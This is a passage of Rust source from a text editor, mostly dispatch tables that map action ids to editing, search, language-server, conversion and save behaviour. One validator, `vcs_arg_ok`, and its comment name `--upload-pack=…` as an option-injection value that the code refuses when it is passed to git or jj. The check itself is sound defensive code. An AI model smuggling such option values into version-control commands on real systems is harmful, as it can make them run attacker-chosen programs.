            "project.configure" => self.open_project_command_prompt(ProjectSlot::Configure, None),
            "project.compile" => self.open_project_command_prompt(ProjectSlot::Compile, None),
            "project.test" => self.open_project_command_prompt(ProjectSlot::Test, None),
            "project.install" => self.open_project_command_prompt(ProjectSlot::Install, None),
            "project.package" => self.open_project_command_prompt(ProjectSlot::Package, None),
            "project.run" => self.open_project_command_prompt(ProjectSlot::Run, None),
            "project.test_at_point" => self.project_test_at_point(),
            "project.run_task" => self.open_project_run_task(),
            "project.repeat_last_task" => self.repeat_last_project_task(),
            "project.reload_env" => self.reload_project_env(),
            "project.discard_command_cache" => self.discard_project_command_cache(),
            "project.subproject.find_file" => self.open_subproject_find_file(),
            "project.subproject.configure" => {
                self.open_subproject_command_prompt(ProjectSlot::Configure);
            }
            "project.subproject.compile" => {
                self.open_subproject_command_prompt(ProjectSlot::Compile);
            }
            "project.subproject.test" => self.open_subproject_command_prompt(ProjectSlot::Test),
            "project.subproject.install" => {
                self.open_subproject_command_prompt(ProjectSlot::Install);
            }
            "project.subproject.package" => {
                self.open_subproject_command_prompt(ProjectSlot::Package);
            }
            "project.subproject.run" => self.open_subproject_command_prompt(ProjectSlot::Run),
            a if self.run_cmake_action(a) => {}
            _ => return false,
        }
        true
    }

    #[cfg(any(feature = "git", feature = "jj"))]
    /// Whether `s` may be passed to `git`/`jj` as one user-typed argument
    /// (T569). It reaches the program as a single argv element, so shell
    /// metacharacters are inert; what remains is refusing empty or control
    /// input and, when `allow_dash` is `false` (a positional argument such as a
    /// clone URL), a leading `-` that the program would read as an option
    /// (`--upload-pack=…`).
    fn vcs_arg_ok(s: &str, allow_dash: bool) -> bool {
        !s.is_empty() && !s.chars().any(char::is_control) && (allow_dash || !s.starts_with('-'))
    }

    /// Dispatch a buffer-editing action (`edit.undo`/`redo`/`cut`/`copy`/
    /// `paste`/`toggle_comment`, the `edit.case_*` transforms, and the
    /// whole-line operations). Returns `true` if `action` was handled. Extracted
    /// from [`App::run_action`] to keep that function within the line limit.
    fn run_edit_action(&mut self, action: &str) -> bool {
        // Read-only buffers block editing commands, but not copy/navigation/search
        // and pure selection. Scoped to `edit.*` so probing this dispatcher for a
        // non-edit action (it's tried for every action) never consumes it.
        if action.starts_with("edit.")
            && self.active_read_only()
            && Self::edit_action_mutates(action)
        {
            self.status = t!("status.read_only_blocked").to_string();
            return true;
        }
        match action {
            "edit.undo" | "edit.redo" if self.cowork_undo(action == "edit.undo") => {}
            "edit.undo" => {
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.apply(UndoAction {});
                    t.dirty = true;
                }
            }
            "edit.redo" => {
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.apply(RedoAction {});
                    t.dirty = true;
                }
            }
            "edit.undo_branch" => self.switch_undo_branch(),
            "edit.undo_tree" => self.open_undo_tree(),
            "edit.cut" => {
                let killed = self
                    .editor
                    .active_tab_mut()
                    .and_then(|t| t.editor.get_selection_text());
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.apply(CutAction {});
                    t.dirty = true;
                    t.preview = false;
                }
                self.record_clipboard(killed);
            }
            "edit.copy" => {
                let copied = self
                    .editor
                    .active_tab_mut()
                    .and_then(|t| t.editor.get_selection_text());
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.apply(CopyAction {});
                }
                self.record_clipboard(copied);
            }
            "edit.paste" => {
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.apply(PasteAction {});
                    t.dirty = true;
                    t.preview = false;
                }
            }
            "edit.paste_from_history" => self.open_clipboard_chooser(),
            "edit.toggle_comment" => {
                if let Some(t) = self.editor.active_tab_mut()
                    && !t.is_image()
                {
                    // Comments the cursor line, or every line touched by the
                    // selection; the editor picks the language's token.
                    t.editor.apply(ToggleComment {});
                    t.dirty = true;
                    t.preview = false;
                }
            }
            "edit.emmet_expand" => self.emmet_expand(),
            "edit.toggle_value" => self.smart_toggle(),
            "edit.comment_banner" => self.comment_banner(),
            "edit.transpose_chars" => self.transpose(crate::textops::transpose_chars_at),
            "edit.transpose_words" => self.transpose(crate::textops::transpose_words_at),
            "edit.transpose_lines" => self.transpose(crate::textops::transpose_lines_at),
            "edit.transpose_sentences" => self.transpose(crate::textops::transpose_sentences_at),
            "edit.transpose_paragraphs" => self.transpose(crate::textops::transpose_paragraphs_at),
            "edit.transpose_sections" => self.transpose(crate::textops::transpose_sections_at),
            "edit.delete.character" => self.delete_unit(crate::textops::delete_char_at),
            "edit.delete.word" => self.delete_unit(crate::textops::delete_word_at),
            "edit.delete.sentence" => self.delete_unit(crate::textops::delete_sentence_at),
            "edit.delete.paragraph" => self.delete_unit(crate::textops::delete_paragraph_at),
            "edit.delete.section" => self.delete_unit(crate::textops::delete_section_at),
            "edit.wrap" => self.wrap_text(),
            "edit.increment_number" => self.bump_number(1),
            "edit.decrement_number" => self.bump_number(-1),
            "edit.align.equals" => {
                self.transform_selection_or_buffer(|s| crate::align::on_delimiter(s, '='));
            }
            "edit.align.colon" => {
                self.transform_selection_or_buffer(|s| crate::align::on_delimiter(s, ':'));
            }
            "edit.align.comma" => {
                self.transform_selection_or_buffer(|s| crate::align::on_delimiter(s, ','));
            }
            "edit.align.pipe" => {
                self.transform_selection_or_buffer(|s| crate::align::on_delimiter(s, '|'));
            }
            _ => return self.run_text_transform_action(action),
        }
        true
    }

    /// Dispatch a case-change / line-operation / EOL text transform. Returns
    /// `true` if `action` was handled. Extracted to keep [`App::run_edit_action`]
    /// within the line limit; the read-only guard there runs before this is
    /// reached, so mutation protection is preserved.
    fn run_text_transform_action(&mut self, action: &str) -> bool {
        match action {
            "edit.case_upper" => self.change_case(crate::case::upper),
            "edit.case_lower" => self.change_case(crate::case::lower),
            "edit.case_title" => self.change_case(crate::case::title),
            "edit.case_kebab" => self.change_case(crate::case::kebab),
            "edit.case_snake" => self.change_case(crate::case::snake),
            "edit.case_camel" => self.change_case(crate::case::camel),
            "edit.case_pascal" => self.change_case(crate::case::pascal),
            "edit.select_all" => self.editor.select_all(),
            "edit.duplicate_line" => self.editor.duplicate_line(),
            "edit.join_lines" => self.editor.join_lines(),
            "edit.sort_lines" => self.editor.sort_lines(),
            "edit.trim_trailing_whitespace" => self.editor.trim_trailing_whitespace(),
            "edit.remove_duplicate_lines" => self.editor.remove_duplicate_lines(),
            "edit.reverse_lines" => self.editor.reverse_lines(),
            "edit.squeeze_blank_lines" => {
                self.transform_selection_or_buffer(crate::textops::squeeze_blank_lines);
            }
            "edit.eol_lf" => self.transform_selection_or_buffer(crate::textops::to_lf),
            "edit.eol_crlf" => self.transform_selection_or_buffer(crate::textops::to_crlf),
            "tools.convert.rot13" => self.transform_selection_or_buffer(crate::textops::rot13),
            "edit.pipe_selection" => self.begin_pipe_selection(true),
            "edit.insert_command_output" => self.begin_pipe_selection(false),
            "edit.sort_unique" => self.editor.sort_unique(),
            "edit.shuffle" => self.editor.shuffle_lines(),
            _ => return false,
        }
        true
    }

    /// Dispatch an editor motion, selection, find/search, or navigation action
    /// (`edit.*` motions, `search.*`, `nav.*`, `lsp.*`). Returns `true` if
    /// `action` was handled. Extracted from [`App::run_action`] to keep that
    /// function within the line limit.
    fn run_motion_action(&mut self, action: &str) -> bool {
        match action {
            "edit.move_line_up" => {
                let area = self.editor_view();
                self.editor.move_line(false, area);
            }
            "edit.move_line_down" => {
                let area = self.editor_view();
                self.editor.move_line(true, area);
            }
            "edit.match_bracket" => {
                let area = self.editor_view();
                self.editor.jump_matching_bracket(area);
            }
            "edit.select_more" => {
                let area = self.editor_view();
                self.editor.select_word(true, area);
            }
            "edit.select_less" => {
                let area = self.editor_view();
                self.editor.select_word(false, area);
            }
            "edit.select_all_occurrences" => {
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.add_all_occurrences();
                }
            }
            "edit.column_select_down" => {
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.column_select(true);
                }
            }
            "edit.column_select_up" => {
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.column_select(false);
                }
            }
            "edit.select_line" => {
                let area = self.editor_view();
                self.editor.select_line(area);
            }
            "edit.select_paragraph" => {
                let area = self.editor_view();
                self.editor.select_paragraph(area);
            }
            "edit.select_section" => {
                let area = self.editor_view();
                self.editor.select_section(area);
            }
            "edit.go_first" => {
                let area = self.editor_view();
                self.editor.cursor_document_start(area);
            }
            "edit.go_last" => {
                let area = self.editor_view();
                self.editor.cursor_document_end(area);
            }
            "edit.line_start" => self.editor.cursor_line_start(),
            "edit.line_end" => self.editor.cursor_line_end(),
            "edit.para_start" => {
                let area = self.editor_view();
                self.editor.cursor_paragraph_start(area);
            }
            "edit.para_end" => {
                let area = self.editor_view();
                self.editor.cursor_paragraph_end(area);
            }
            "edit.section_start" => {
                let area = self.editor_view();
                self.editor.cursor_section_start(area);
            }
            "edit.section_end" => {
                let area = self.editor_view();
                self.editor.cursor_section_end(area);
            }
            "nav.goto_line" => self.open_palette_seeded(":"),
            "nav.goto_symbol" => self.open_palette_seeded("@"),
            "nav.goto_workspace_symbol" => self.open_palette_seeded("@@"),
            "nav.switch_buffer" => self.open_palette_seeded("#"),
            "nav.outline" => self.open_outline(),
            // Named wrappers around `editor_motion` so a keybinding table
            // (`vix-keybindings`) can reference them as plain action ids —
            // added for the Emacs keymap's conversion (T104a); nothing here
            // is Emacs-specific, so a later keymap's own conversion should
            // reuse these rather than adding a second set.
            "motion.char_right" => self.editor_motion(KeyCode::Right),
            "motion.char_left" => self.editor_motion(KeyCode::Left),
            "motion.line_down" => self.editor_motion(KeyCode::Down),
            "motion.line_up" => self.editor_motion(KeyCode::Up),
            "motion.home" => self.editor_motion(KeyCode::Home),
            "motion.end" => self.editor_motion(KeyCode::End),
            "motion.page_down" => self.editor_motion(KeyCode::PageDown),
            "motion.page_up" => self.editor_motion(KeyCode::PageUp),
            "motion.delete_forward" => self.editor_motion(KeyCode::Delete),
            "edit.keyboard_quit" => self.status = t!("status.emacs_quit").to_string(),
            _ => return self.run_search_action(action),
        }
        true
    }

    /// Dispatch a find/replace/workspace-search action. Returns `true` if
    /// `action` was handled. Extracted to keep [`App::run_motion_action`] within
    /// the line limit; falls through to [`App::run_lsp_action`].
    fn run_search_action(&mut self, action: &str) -> bool {
        match action {
            "edit.find" => {
                self.start_search(false);
            }
            "edit.find_next" => self.find_step(true),
            "edit.find_prev" => self.find_step(false),
            "edit.replace" => {
                self.start_search(true);
            }
            "edit.query_replace" => {
                self.start_search(true)
                    .flags
                    .insert(SearchFlags::INTERACTIVE);
            }
            "search.workspace" => self.open_workspace_search(false),
            "search.subproject" => self.open_subproject_search(),
            "search.workspace_replace" => self.open_workspace_search(true),
            "search.edit_results" => self.open_wgrep_results(),
            "explorer.edit_directory" => self.open_dir_edit(),
            "edit.structural_replace" => self.open_structural_pattern_prompt(false),
            "edit.structural_replace_workspace" => self.open_structural_pattern_prompt(true),
            "search.workspace_dock" => {
                self.prompt = Some(Prompt::new(
                    PromptKind::SearchToDock,
                    t!("prompt.search_dock").to_string(),
                ));
            }
            "search.next_selection" => self.find_selection(true),
            "search.prev_selection" => self.find_selection(false),
            _ => return self.run_lsp_action(action),
        }
        true
    }

    /// Dispatch a language-server action (definition/implementation/references/
    /// formatting/symbols/hover/completion/diagnostics). Returns `true` if
    /// `action` was handled. Extracted to keep [`App::run_motion_action`] within
    /// the line limit.
    fn run_lsp_action(&mut self, action: &str) -> bool {
        match action {
            "nav.goto_definition" => self.goto_definition(),
            "nav.goto_implementation" => self.goto_implementation(),
            "nav.goto_type_definition" => self.goto_type_definition(),
            "lsp.references" => self.find_references(),
            "lsp.call_hierarchy" => self.start_hierarchy(HierarchyDirection::Incoming),
            "lsp.call_hierarchy_outgoing" => self.start_hierarchy(HierarchyDirection::Outgoing),
            "lsp.type_hierarchy_supertypes" => {
                self.start_hierarchy(HierarchyDirection::Supertypes);
            }
            "lsp.type_hierarchy_subtypes" => self.start_hierarchy(HierarchyDirection::Subtypes),
            "lsp.format" => self.lsp_format(),
            "lsp.document_symbols" => self.request_document_symbols(),
            "lsp.signature_help" => self.lsp_signature_help(),
            "lsp.workspace_symbols" => {
                if let Some(path) = self.active_path().filter(|p| self.lsp.handles(p)) {
                    self.prompt = Some(Prompt::new(
                        PromptKind::WorkspaceSymbol,
                        t!("prompt.workspace_symbol").to_string(),
                    ));
                    // A server still starting or indexing answers late or
                    // short: say so before the query is typed (T924).
                    if let Some(note) = self.lsp_readiness_notice(&path) {
                        self.status = note;
                    }
                } else {
                    self.status = t!("status.lsp_inactive").to_string();
                }
            }
            "lsp.hover" => self.lsp_hover(),
            "lsp.restart" => self.lsp_restart(),
            "lsp.show_log" => self.lsp_show_log(),
            "lsp.status" => self.open_lsp_status(),
            "lsp.complete" => self.lsp_complete(),
            "inline_completion.trigger" => self.ghost_trigger(),
            "inline_completion.accept" => {
                self.ghost_accept(false);
            }
            "inline_completion.accept_word" => {
                self.ghost_accept(true);
            }
            "inline_completion.dismiss" => self.ghost_dismiss(),
            "lsp.diagnostics" => self.open_diagnostics_panel(),
            "tools.todo_finder" => self.open_todo_finder(),
            "tools.todo_tree" => self.open_todo_tree(),
            a if self.run_http_action(a) => {}
            a if self.run_ide_parity_action(a) => {}
            a if self.run_code_lens_action(a) => {}
            a if self.run_doc_link_action(a) => {}
            a if self.run_hl7_action(a) => {}
            a if self.run_fhir_action(a) => {}
            a if self.run_cowork_action(a) => {}
            a if self.run_jupyter_action(a) => {}
            "lsp.rename" => self.begin_lsp_rename(),
            "lsp.code_action" => self.request_code_action(),
            // `lsp.*` ids stay as aliases for saved keybindings; the `edit.*`
            // ids are the ungated ones (offline Tree-sitter fallback, T835).
            "edit.expand_selection" | "lsp.expand_selection" => self.request_selection_range(true),
            "edit.shrink_selection" | "lsp.shrink_selection" => self.request_selection_range(false),
            "lsp.highlight" => self.request_document_highlight(),
            "lsp.linked_edit" => self.request_linked_editing(),
            "lsp.apply_previewed_edit" => self.apply_previewed_edit(),
            "lsp.cancel_previewed_edit" => self.cancel_previewed_edit(),
            "lsp.revert_workspace_edit" => self.revert_workspace_edit(),
            "view.inlay_hints" => self.toggle_inlay_hints(),
            "editor.fold_toggle" => {
                self.org_install_fold_ranges();
                self.toggle_fold_at_cursor();
            }
            "editor.fold" => {
                self.org_install_fold_ranges();
                self.fold_at_cursor(true);
            }
            "editor.unfold" => self.fold_at_cursor(false),
            "editor.fold_all" => {
                // An Org buffer folds by headline without a language server.
                self.org_install_fold_ranges();
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.fold_all();
                }
            }
            "editor.unfold_all" => {
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.unfold_all();
                }
            }
            _ => return false,
        }
        true
    }

    /// Dispatch a text-transforming tool action (`tools.insert.*`,
    /// `tools.checksum.*`, `tools.convert.*`, `tools.format.*`). Returns `true`
    /// if `action` was handled. Extracted from [`App::run_action`] to keep that
    /// function within the line limit.
    fn run_text_tool_action(&mut self, action: &str) -> bool {
        match action {
            "tools.insert.uuid.v1" => self.insert_content(&crate::uuid_tool::v1()),
            "tools.insert.uuid.v2" => self.insert_content(&crate::uuid_tool::v2()),
            "tools.insert.uuid.v3" => self.insert_content(&crate::uuid_tool::v3()),
            "tools.insert.uuid.v4" => self.insert_content(&crate::uuid_tool::v4()),
            "tools.insert.uuid.v5" => self.insert_content(&crate::uuid_tool::v5()),
            "tools.insert.uuid.v6" => self.insert_content(&crate::uuid_tool::v6()),
            "tools.insert.uuid.v7" => self.insert_content(&crate::uuid_tool::v7()),
            "tools.insert.uuid.v8" => self.insert_content(&crate::uuid_tool::v8()),
            "tools.insert.zid.128" => self.insert_content(&crate::zid_tool::generate(16)),
            "tools.insert.zid.256" => self.insert_content(&crate::zid_tool::generate(32)),
            "tools.insert.zid.512" => self.insert_content(&crate::zid_tool::generate(64)),
            a if self.insert_markdown(a) => {}
            a if self.insert_html(a) => {}
            a if self.insert_sql(a) => {}
            a if self.insert_latex(a) => {}
            a if self.insert_org(a) => {}
            a if self.draw_insert(a) => {}
            a if self.insert_marker(a) => {}
            a if self.surround(a) => {}
            a if self.insert_block(a) => {}
            a if self.org_action(a) => {}
            a if self.insert_dynamic(a) => {}
            "tools.checksum.sha256" => {
                self.transform_selection_or_buffer(crate::checksum_tool::sha256_hex);
            }
            "tools.checksum.sha512" => {
                self.transform_selection_or_buffer(crate::checksum_tool::sha512_hex);
            }
            "tools.checksum.md5" => {
                self.transform_selection_or_buffer(crate::checksum_tool::md5_hex);
            }
            "tools.checksum.crc32" => {
                self.transform_selection_or_buffer(crate::checksum_tool::crc32_hex);
            }
            _ => return self.run_convert_action(action),
        }
        true
    }

    /// Dispatch a `tools.convert.*` / `tools.format.*` text conversion. Returns
    /// `true` if `action` was handled. Extracted to keep
    /// [`App::run_text_tool_action`] within the line limit.
    fn run_convert_action(&mut self, action: &str) -> bool {
        match action {
            "tools.convert.base64.encode" => {
                self.transform_selection_or_buffer_try(crate::base64_tool::encode);
            }
            "tools.convert.base64.decode" => {
                self.transform_selection_or_buffer_try(crate::base64_tool::decode);
            }
            "tools.convert.url.encode" => {
                self.transform_selection_or_buffer_try(crate::url_tool::encode);
            }
            "tools.convert.url.decode" => {
                self.transform_selection_or_buffer_try(crate::url_tool::decode);
            }
            "tools.convert.csv.json" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_csv_into_json_tool::convert,
                );
            }
            "tools.convert.csv.tsv" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_csv_into_tsv_tool::convert,
                );
            }
            "tools.convert.tsv.csv" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_tsv_into_csv_tool::convert,
                );
            }
            "tools.convert.tsv.json" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_tsv_into_json_tool::convert,
                );
            }
            "tools.convert.json.csv" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_json_into_csv_tool::convert,
                );
            }
            "tools.convert.json.tsv" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_json_into_tsv_tool::convert,
                );
            }
            "tools.convert.json.yaml" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_json_into_yaml_tool::convert,
                );
            }
            "tools.convert.yaml.json" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_yaml_into_json_tool::convert,
                );
            }
            "tools.convert.json.toml" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_json_into_toml_tool::convert,
                );
            }
            "tools.convert.toml.json" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_toml_into_json_tool::convert,
                );
            }
            "tools.convert.markdown.html" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_markdown_into_html_tool::convert,
                );
            }
            "tools.convert.html.markdown" => {
                self.transform_selection_or_buffer_try(
                    crate::convert_from_html_into_markdown_tool::convert,
                );
            }
            "tools.convert.unit" => self.open_unit_converter(),
            "tools.convert.jwt" => self.transform_selection_or_buffer_try(crate::jwt_tool::decode),
            "tools.convert.number.dec" => {
                self.transform_selection_or_buffer_try(crate::base_tool::to_dec);
            }
            "tools.convert.number.hex" => {
                self.transform_selection_or_buffer_try(crate::base_tool::to_hex);
            }
            "tools.convert.number.bin" => {
                self.transform_selection_or_buffer_try(crate::base_tool::to_bin);
            }
            "tools.convert.number.oct" => {
                self.transform_selection_or_buffer_try(crate::base_tool::to_oct);
            }
            _ => return self.run_format_action(action),
        }
        true
    }

    /// Dispatch a `tools.format.*` pretty/minify action. Returns `true` if
    /// `action` was handled. Extracted to keep [`App::run_convert_action`] within
    /// the line limit.
    fn run_format_action(&mut self, action: &str) -> bool {
        match action {
            "tools.format.json_pretty" => {
                self.transform_selection_or_buffer_try(crate::format_tool::json_pretty);
            }
            "tools.format.json_minify" => {
                self.transform_selection_or_buffer_try(crate::format_tool::json_minify);
            }
            "tools.format.yaml" => {
                self.transform_selection_or_buffer_try(crate::format_tool::yaml_format);
            }
            "tools.format.toml" => {
                self.transform_selection_or_buffer_try(crate::format_tool::toml_format);
            }
            _ => return false,
        }
        true
    }

    /// Dispatch a `snake_case` action from the `spec/actions/actions.tsv` catalog.
    /// Returns `true` if the id was handled. Editing actions are applied to the
    /// active tab's editor; app-level ones delegate to existing behavior; a few
    /// mode/macro actions are not yet implemented (they report via the status).
    /// Dispatch a cursor-movement, selection, word, line-motion, or paragraph
    /// catalog action against the active editor. `view_h` is the viewport height
    /// for page-relative motions. Returns `true` if `id` was handled. Extracted
    /// from [`App::run_named_action`] to keep that function within the line
    /// limit.
    fn run_cursor_action(&mut self, id: &str, view_h: usize) -> bool {
        // Editor motion/selection (no buffer change).
        macro_rules! ed {
            ($m:ident) => {{
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.$m();
                }
            }};
        }
        // Editor motion that needs the viewport height.
        macro_rules! edh {
            ($m:ident) => {{
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.$m(view_h);
                }
            }};
        }
        match id {
            // cursor movement
            "cursor_up" => ed!(cursor_up),
            "cursor_down" => ed!(cursor_down),
            "cursor_left" => ed!(cursor_left),
            "cursor_right" => ed!(cursor_right),
            "cursor_start" | "start" => ed!(cursor_start),
            "cursor_end" | "end" => ed!(cursor_end),
            "cursor_page_up" | "page_up" => edh!(page_up),
            "cursor_page_down" | "page_down" => edh!(page_down),
            "half_page_up" => edh!(half_page_up),
            "half_page_down" => edh!(half_page_down),
            "cursor_to_view_top" => ed!(cursor_to_view_top),
            "cursor_to_view_center" => edh!(cursor_to_view_center),
            "cursor_to_view_bottom" => edh!(cursor_to_view_bottom),
            "center" => edh!(center),
            "scroll_up" => ed!(scroll_up),
            "scroll_down" => edh!(scroll_down),
            // selection
            "select_up" => ed!(select_up),
            "select_down" => ed!(select_down),
            "select_left" => ed!(select_left),
            "select_right" => ed!(select_right),
            "select_to_start" => ed!(select_to_start),
            "select_to_end" => ed!(select_to_end),
            "select_page_up" => edh!(select_page_up),
            "select_page_down" => edh!(select_page_down),
            "select_all" => ed!(select_all),
            "select_line" => ed!(select_line),
            "deselect" => ed!(deselect),
            // word / sub-word
            "word_right" => ed!(word_right),
            "word_left" => ed!(word_left),
            "sub_word_right" => ed!(sub_word_right),
            "sub_word_left" => ed!(sub_word_left),
            "select_word_right" => ed!(select_word_right),
            "select_word_left" => ed!(select_word_left),
            "select_sub_word_right" => ed!(select_sub_word_right),
            "select_sub_word_left" => ed!(select_sub_word_left),
            // line motions
            "start_of_line" => ed!(start_of_line),
            "end_of_line" => ed!(end_of_line),
            "start_of_text" => ed!(start_of_text),
            "start_of_text_toggle" => ed!(start_of_text_toggle),
            "select_to_start_of_line" => ed!(select_to_start_of_line),
            "select_to_end_of_line" => ed!(select_to_end_of_line),
            "select_to_start_of_text" => ed!(select_to_start_of_text),
            "select_to_start_of_text_toggle" => ed!(select_to_start_of_text_toggle),
            // paragraph
            "paragraph_next" => ed!(paragraph_next),
            "paragraph_previous" => ed!(paragraph_previous),
            "select_to_paragraph_next" => ed!(select_to_paragraph_next),
            "select_to_paragraph_previous" => ed!(select_to_paragraph_previous),
            _ => return false,
        }
        true
    }

    /// Dispatch a line-operation, navigation, search, file, tab, split, or
    /// app-toggle catalog action, mostly by delegating to [`App::run_action`].
    /// Returns `true` if `id` was handled. Extracted from
    /// [`App::run_named_action`] to keep that function within the line limit.
    fn run_app_action(&mut self, id: &str) -> bool {
        match id {
            "move_lines_up" => self.run_action("edit.move_line_up"),
            "move_lines_down" => self.run_action("edit.move_line_down"),
            "join_lines" => self.run_action("edit.join_lines"),
            "sort_lines" => self.run_action("edit.sort_lines"),
            "trim_trailing_whitespace" => self.run_action("edit.trim_trailing_whitespace"),
            "remove_duplicate_lines" => self.run_action("edit.remove_duplicate_lines"),
            "reverse_lines" => self.run_action("edit.reverse_lines"),
            "sort_unique" => self.run_action("edit.sort_unique"),
            "shuffle" => self.run_action("edit.shuffle"),
            // navigation
            "jump_to_matching_brace" => self.run_action("edit.match_bracket"),
            "jump_line" => self.run_action("nav.goto_line"),
            // search
            "find" | "find_literal" => self.run_action("edit.find"),
            "find_next" => self.run_action("edit.find_next"),
            "find_previous" => self.run_action("edit.find_prev"),
            "unhighlight_search" | "reset_search" => {
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.remove_marks();
                }
            }
            "toggle_highlight_search" => self.toggle_search_highlight(),
            // files
            "save" => self.save(),
            "save_all" => self.run_action("file.save_all"),
            "save_as" => self.run_action("file.save_as"),
            "open_file" => self.run_action("file.open"),
            // tabs
            "add_tab" => self.run_action("file.new"),
            "next_tab" => self.run_action("tab.next"),
            "previous_tab" => self.run_action("tab.prev"),
            "first_tab" => self.editor.active = 0,
            "last_tab" => self.editor.active = self.editor.tabs.len().minus(1),
            // splits
            "vsplit" => self.run_action("view.split_vertical"),
            "hsplit" => self.run_action("view.split_horizontal"),
            "unsplit" => self.run_action("view.unsplit"),
            "next_split" | "previous_split" => self.run_action("view.focus_other_pane"),
            "first_split" => self.focus_split_pane(0),
            "last_split" => self.focus_split_pane(usize::MAX),
            // toggles / app
            "toggle_help" | "toggle_key_menu" => {
                if self.help.is_some() {
                    self.help = None;
                } else {
                    self.open_help();
                }
            }
            "toggle_diff_gutter" => self.run_action("view.scrollbar"),
            "escape" => {
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.clear_carets();
                    t.editor.clear_selection();
                }
            }
            "clear_status" | "clear_info" => self.status = String::new(),
            "quit" | "quit_all" | "force_quit" => self.run_action("file.quit"),
            "none" => {}
            _ => return false,
        }
        true
    }

    /// Dispatch the editor-level actions (cursor motion, selection, edits, folding, shell mode,
    /// suspend and similar) that are small enough to be one-liners over the active tab. Returns
    /// `false` for ids it does not own so the caller falls through to the next dispatcher.
    fn run_named_action(&mut self, id: &str) -> bool {
        let view_h = usize::from(self.editor_view().height);
        // Editor motion/selection (no buffer change).
        macro_rules! ed {
            ($m:ident) => {{
                if let Some(t) = self.editor.active_tab_mut() {
                    t.editor.$m();
                }
            }};
        }
        // Editor edit (marks the buffer dirty). A read-only buffer refuses it,
        // as `edit.*` does (these are the keymaps' bare action names).
        macro_rules! edm {
            ($m:ident) => {{
                if self.active_read_only() {
                    self.status = t!("status.read_only_blocked").to_string();
                } else {
                    if let Some(t) = self.editor.active_tab_mut() {
                        t.editor.$m();
                    }
                    self.mark_active_dirty();
                }
            }};
        }
        match id {
            _ if self.run_cursor_action(id, view_h) => {}
            "delete_word_right" => edm!(delete_word_right),
            "delete_word_left" => edm!(delete_word_left),
            "cut_to_line_end" => edm!(cut_to_line_end),
            "select_word" => ed!(select_word),
            "delete_sub_word_right" => edm!(delete_sub_word_right),
            "delete_sub_word_left" => edm!(delete_sub_word_left),
            // editing
            "insert_newline" => edm!(insert_newline),
            "insert_tab" => edm!(insert_tab),
            "backspace" => edm!(backspace),
            "delete" => edm!(delete),
            "undo" => edm!(undo),
            "redo" => edm!(redo),
            "copy" => ed!(copy),
            "copy_line" => ed!(copy_line),
            "cut" => edm!(cut),
            "cut_line" => edm!(cut_line),
            "paste" | "paste_primary" => edm!(paste),
            "duplicate" => edm!(duplicate),
            "duplicate_line" => edm!(duplicate_line),
            "delete_line" => edm!(delete_line),
            "indent_line" | "indent_selection" => edm!(indent_line),
            "outdent_line" | "outdent_selection" => edm!(outdent_line),
            // multiple cursors
            _ if self.run_multi_cursor_catalog(id) => {}
            _ if self.run_app_action(id) => {}
            // not implemented yet (modes, macros, suspend, autocomplete, …)
            "diff_next" => self.diff_goto(true),
            "diff_previous" => self.diff_goto(false),
            "toggle_overwrite_mode" => {
                self.flags.toggle(AppFlags::OVERWRITE);
                self.status = t!(if self.flags.contains(AppFlags::OVERWRITE) {
                    "status.overwrite_on"
                } else {
                    "status.overwrite_off"
                })
                .to_string();
            }
            "toggle_ruler" => {
                self.visible.toggle(Visible::RULER);
                self.status = t!(if self.visible.contains(Visible::RULER) {
                    "status.ruler_on"
                } else {
                    "status.ruler_off"
                })
                .to_string();
            }
            "macro.record" => {
                if self.macro_state == MacroState::Recording {
                    self.macro_state = MacroState::Idle;
                    self.status =
                        t!("status.macro_recorded", count = self.macro_keys.len()).to_string();
                } else {
                    self.macro_state = MacroState::Recording;
                    self.macro_keys.clear();
                    self.status = t!("status.macro_recording").to_string();
                }
            }
            "macro.play" => self.play_macro(),
            "macro.save" => self.begin_save_macro(),
            "macro.play_saved" => self.open_macro_chooser(),
            "autocomplete" => self.autocomplete(true),
            "cycle_autocomplete_back" => self.autocomplete(false),
            "command_mode" => self.open_palette(),
            "shell_mode" => self.begin_run_command(),
            "suspend" => self.flags.insert(AppFlags::SUSPEND_REQUESTED),
            _ => return false,
        }
        true
    }

    /// Save the active tab, in order of precedence: a Cowork shared-in buffer asks the host to
    /// save; wgrep-results and directory-edit buffers go to their apply-confirm instead of the
    /// disk; images and read-only buffers refuse; a buffer without a path becomes Save As; a
    /// file the user cannot write offers Save As; otherwise write it, live-reload settings
    /// files, then format on save through Prettier or the language server (a second save lands
    /// when the formatting edits arrive).
    fn save(&mut self) {
        // A notebook cell's own tab (T804) saves into its notebook.
        if self.notebook_cell_finish() {
            return;
        }
        // A buffer shared in from a Cowork host is saved by the host.
        if self.cowork_intercept_save() {
            return;
        }
        if self.active_tab_is_wgrep_results() {
            self.prepare_wgrep_confirm();
            return;
        }
        if self.active_tab_is_dir_edit() {
            self.prepare_dir_edit_confirm();
            return;
        }
        if self.editor.active_tab().is_some_and(Tab::is_image) {
            self.status = t!("status.image_readonly").into();
            return;
        }
        // T207's commit-diff / file-at-revision tabs (and any buffer the
        // user toggled read-only) carry a real `path` -- possibly a
        // synthetic one that isn't a real file -- so this must be checked
        // before the "no path" branch below, not folded into it.
        if self.active_read_only() {
            self.status = t!("status.read_only_blocked").into();
            return;
        }
